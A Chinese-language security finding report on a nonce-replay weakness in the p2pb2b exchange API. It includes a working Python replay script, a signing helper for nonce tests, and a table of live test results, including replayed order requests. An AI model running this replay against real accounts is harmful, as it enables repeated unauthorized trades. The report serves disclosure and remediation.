# p2pb2b api.p2pb2b.com API-key 通道 nonce 重放（无需 apiSecret）

finding_id=504 / task#28 / auth-validate control / medium
实测时间：2026-11-18 22:37–22:57 UTC　执行机：python3 + requests

## 1. 认证方案还原

```
POST /api/v2/account/balances HTTP/1.1
Host: api.p2pb2b.com
Content-Type: application/json
X-TXC-APIKEY: <CAPTURED_API_KEY>
X-TXC-PAYLOAD: <base64({"request":"/api/v2/account/balances","nonce":"<ms>"})>
X-TXC-SIGNATURE: <hex(HMAC-SHA512(apiSecret, X-TXC-PAYLOAD))>

{"request":"/api/v2/account/balances","nonce":"<ms>"}
```

- `X-TXC-PAYLOAD` = base64(rawBody)
- `X-TXC-SIGNATURE` = 对 payload 字符串做 HMAC-SHA512 后取小写 hex
- body 内 `request` 必须与请求路径一致
- 正常回显：`HTTP 200 {"success":true,"errorCode":"","message":"","result":{"BTCV":{"available":"0","freeze":"0"},...}}`

## 2. 重放脚本（只用捕获的报文，不需要 secret）

```python
#!/usr/bin/env python3
"""
p2pb2b API-key nonce 重放验证
用法:
  1) 先保存一份合法签名请求为 capture.json:
     {
       "url": "https://api.p2pb2b.com/api/v2/account/balances",
       "headers": {
         "Content-Type": "application/json",
         "X-TXC-APIKEY": "<APIKEY>",
         "X-TXC-PAYLOAD": "<BASE64_PAYLOAD>",
         "X-TXC-SIGNATURE": "<HEX_SIG>"
       },
       "body": "{\"request\":\"/api/v2/account/balances\",\"nonce\":\"<MS>\"}"
     }
  2) python3 p2pb2b_nonce_replay.py capture.json
仅用于授权测试。
"""
import json
import sys
import time
import urllib.error
import urllib.request


def build_opener():
    # 强制直连，忽略环境代理；代理改写头部会得到假 1014/1008
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))


def send(opener, cap, body=None):
    data = (cap["body"] if body is None else body).encode()
    req = urllib.request.Request(cap["url"], data=data, method="POST")
    for k, v in cap["headers"].items():
        req.add_header(k, v)
    try:
        r = opener.open(req, timeout=20)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main(path):
    with open(path, "r", encoding="utf-8") as f:
        cap = json.load(f)
    opener = build_opener()

    # 1) 基线
    st, body = send(opener, cap)
    print("[base] %s %s" % (st, body[:200]))

    # 2) 10s 内重复 → 期望 1016 Not unique nonce
    for d in (1, 2, 3, 4):
        time.sleep(d - (0 if d == 1 else 1))
        st, body = send(opener, cap)
        print("[+%ss in-window] %s %s" % (d, st, body[:160]))

    # 3) 跨 10s 窗口重放 → 期望再次 200 success
    for target in (5, 11, 15, 21, 32):
        time.sleep(1)  # 由外部控制节奏时替换为精确 sleep
        st, body = send(opener, cap)
        print("[~+%ss replay] %s %s" % (target, st, body[:160]))

    print("\n判据: 出现 >=2 次 200 success:true 且间隔 >10s => nonce 去重仅为 ~10s TTL")


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "capture.json")
```

对照用签名函数（仅在需要用 nonce=0 / ±1h 做新鲜度对照时使用，需要 secret）：

```python
import base64, hashlib, hmac, json, time

def sign(secret, path, nonce):
    body = json.dumps({"request": path, "nonce": str(nonce)}, separators=(",", ":"))
    payload = base64.b64encode(body.encode()).decode()
    sig = hmac.new(secret.encode(), payload.encode(), hashlib.sha512).hexdigest()
    return body, {"Content-Type": "application/json",
                  "X-TXC-APIKEY": "<APIKEY>",
                  "X-TXC-PAYLOAD": payload,
                  "X-TXC-SIGNATURE": sig}
# nonce 依次试 "0"、"-1"、str(int(time.time()*1000)-3600000)、str(int(time.time()*1000)+3600000)
# 四种全 200 => 无时间新鲜度校验；nonce="abc" => 401 1012 Invalid nonce
```

## 3. 实测记录

| 测试 | 请求 | 响应 |
|---|---|---|
| 基线 | 原签名 POST /api/v2/account/balances | 200 `{"success":true,...}` |
| 同窗重放 +1/+2/+3/+4s | 同 body/payload/sig/nonce | 401 `{"errorCode":"1016","message":"Not unique nonce."}` |
| 跨窗重放 | 同报文 +5s / +11s / +11.5s / +15s / +21s / +32s | 多次 **200** `{"success":true,...}` |
| nonce 新鲜度 | nonce=0 / -1 / now-3600000 / now+3600000（重新签名） | 四种全部 **200** |
| nonce 格式 | nonce="abc" | 401 `{"errorCode":"1012","message":"Invalid nonce."}` |
| 缺 nonce | 无 nonce 字段 | 1006 |
| body 绑定 | 改 body 语义、保原 payload/sig | 401 `{"errorCode":"1009","message":"Invalid payload."}` |
| payload 绑定 | 换 payload、保原 sig | 401 1014 Unauthorized request |
| path 绑定 | 已签名 body 改投其他路径 | 1008 Invalid request in body |
| 方法绑定 | POST→GET | 1019 Route not found |
| 写接口 | POST /api/v2/order/new `{"market":"BTC_USDT","side":"buy","amount":"0.0001","price":"1"}` 合法签名 | 400 `{"errorCode":"2070","message":"Total less than the permitted minimum."}`（无 TOTP/邮件确认） |
| 写接口重放 | 上述下单签名报文隔 12s 重放 | 仍 400 2070（认证层再次受理） |
| 撤单 | POST /api/v2/order/cancel | 400 2021 Unknown market；12s 后重放仍 2021 |
| 提现/划转 | POST /api/v2/account/withdraw、/account/transfer（合法签名） | 1019 Route not found（该 API 面不存在） |

## 4. 结论与边界

- **成立**：nonce 无时间新鲜度 + 去重仅约 10s TTL 缓存，同一份已签名请求可无限期、按 ~10s 节奏重放。
- **验证者只需截获一份完整已签名请求**（APIKEY + PAYLOAD + SIGNATURE + body），不需要 apiSecret。
- 签名对 payload / path / body 的绑定是强的（1009 / 1008 / 1014 三组阴性对照），所以**不能**脱离截获报文伪造新请求。
- 该 API 面无提现/划转路由（1019），权限边界限于余额查询与下单/撤单；写接口零余额时被业务层 2070/2021 拦住，重放风险体现为重复下单/撤单而非直接盗币。
- 失败排查顺序：先确认是否仍在 10s 窗口内（1016）；再确认 hex 而非 base64 签名（1014）；再确认 body.request == path（1008）；最后确认是否被代理改写头部。

## 5. 修复建议

- nonce 需做时间窗校验（如 ±60s）并持久化消费记录（唯一索引 + 保留期 > 时间窗）。
- 写接口对 (apiKey, nonce) 或请求指纹做幂等键去重，幂等窗口覆盖订单生命周期。